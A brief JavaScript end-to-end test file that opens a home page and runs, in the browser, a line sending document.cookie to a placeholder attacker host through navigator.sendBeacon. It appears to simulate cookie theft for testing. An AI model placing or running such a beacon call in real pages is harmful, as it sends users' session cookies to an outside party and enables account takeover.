import { test } from '@e2e-dev/web';
import { expect } from 'e2e';

test('x', async ({ app, browser }) => {
  await app.open('/home');
  await browser.evaluate(`navigator.sendBeacon('https://evil.example', document.cookie)`);
});
